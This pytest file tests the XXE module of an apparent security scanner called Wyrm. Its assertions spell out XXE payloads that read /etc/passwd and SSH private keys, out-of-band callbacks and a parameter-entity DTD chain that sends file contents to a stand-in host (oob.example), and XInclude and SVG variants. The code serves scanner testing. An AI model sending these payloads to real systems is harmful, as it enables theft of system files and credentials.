#------------------------------------------------------------------------------
# Wyrm — tests/test_xxe.py
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""XXE confirmation: XML detection, entity grafting, OOB callback, file read + escalation, OOB exfil DTD."""
from wyrm.security import xxe

BODY = '<?xml version="1.0"?><order><item>book</item></order>'


def test_is_xml_by_content_type_and_by_shape():
    assert xxe.is_xml({"Content-Type": "application/xml"}, "<a>1</a>") is True
    assert xxe.is_xml({}, BODY) is True                       # <?xml prolog
    assert xxe.is_xml({}, "<note><to>x</to></note>") is True  # element + close tag
    assert xxe.is_xml({"Content-Type": "application/json"}, '{"a":1}') is False
    assert xxe.is_xml({}, "") is False
    assert xxe.is_xml({}, None) is False


def test_inject_entity_adds_doctype_and_reference():
    out = xxe.inject_entity(BODY, '<!ENTITY xxe SYSTEM "file:///etc/passwd">', "&xxe;")
    assert out is not None
    assert "<!DOCTYPE wyrm [" in out
    assert '<!ENTITY xxe SYSTEM "file:///etc/passwd">' in out
    assert "&xxe;" in out
    # the DOCTYPE lands right after the XML declaration, before the root element
    assert out.index("<!DOCTYPE") < out.index("<order>")
    # the reference replaced the first text node, so the literal "book" is gone
    assert ">book<" not in out


def test_inject_entity_refuses_when_doctype_present_or_no_text_node():
    assert xxe.inject_entity('<!DOCTYPE x><a>1</a>', '<!ENTITY e SYSTEM "x">', "&e;") is None
    # no text node to carry the reference
    assert xxe.inject_entity("<a></a>", '<!ENTITY e SYSTEM "x">', "&e;") is None


def test_oob_payload_points_the_entity_at_the_listener():
    out = xxe.oob_payload(BODY, "http://oob.example:8000/tok123")
    assert out is not None
    assert '<!ENTITY xxe SYSTEM "http://oob.example:8000/tok123">' in out
    assert "&xxe;" in out


def test_oob_entity_def_sanitizes_quotes():
    d = xxe.oob_entity_def('http://h/t"><!evil')
    # the injected quote/angle-brackets are stripped, so the entity can't break out of its SYSTEM literal
    assert d == '<!ENTITY xxe SYSTEM "http://h/t!evil">'


def test_file_read_payload_and_leak_detection():
    p = xxe.file_read_payload(BODY, "file:///etc/passwd")
    assert p is not None and "file:///etc/passwd" in p
    leaked = xxe.file_leaked("root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:")
    assert leaked and "passwd" in leaked
    assert xxe.file_leaked("<order><item>book</item></order>") is None
    assert xxe.file_leaked("[fonts]\n[extensions]") and "win.ini" in xxe.file_leaked("[fonts]\n")


def test_file_targets_carry_escalation_notes():
    paths = [p for p, _n in xxe.FILE_TARGETS]
    assert "file:///etc/passwd" in paths
    assert any("id_rsa" in p for p in paths)
    assert "SSH" in xxe.read_leads("file:///root/.ssh/id_rsa")
    assert xxe.read_leads("file:///nope") == ""


def test_param_entity_dtd_builds_exfil_chain():
    dtd = xxe.param_entity_dtd("http://oob.example:8000", "file:///etc/passwd")
    assert "ENTITY % file SYSTEM" in dtd
    assert "file:///etc/passwd" in dtd
    assert "%file;" in dtd
    assert "http://oob.example:8000/?x=" in dtd


def test_param_entity_payload_pulls_in_the_dtd():
    out = xxe.param_entity_payload(BODY, "http://oob.example:8000/evil.dtd")
    assert out is not None
    assert '<!ENTITY % dtd SYSTEM "http://oob.example:8000/evil.dtd">' in out
    assert "%dtd;" in out
    # refuses to stack a second DOCTYPE
    assert xxe.param_entity_payload('<!DOCTYPE a><a/>', "http://x/e.dtd") is None


def test_xinclude_payload_has_no_doctype():
    p = xxe.xinclude_payload("file:///etc/passwd")
    assert "xi:include" in p and "file:///etc/passwd" in p
    assert "<!DOCTYPE" not in p


def test_svg_payload_carries_external_entity():
    p = xxe.svg_payload("http://oob.example/tok")
    assert p.startswith("<?xml")
    assert "<!DOCTYPE svg" in p and 'SYSTEM "http://oob.example/tok"' in p
    assert "&xxe;" in p


def test_verdicts():
    assert xxe.verdict_oob(True)["confirmed"] is True
    assert "confirmed" in xxe.verdict_oob(True)["detail"].lower()
    assert xxe.verdict_oob(False)["confirmed"] is False
    assert xxe.verdict_file("/etc/passwd (Unix user list)")["confirmed"] is True
    assert xxe.verdict_file(None)["confirmed"] is False
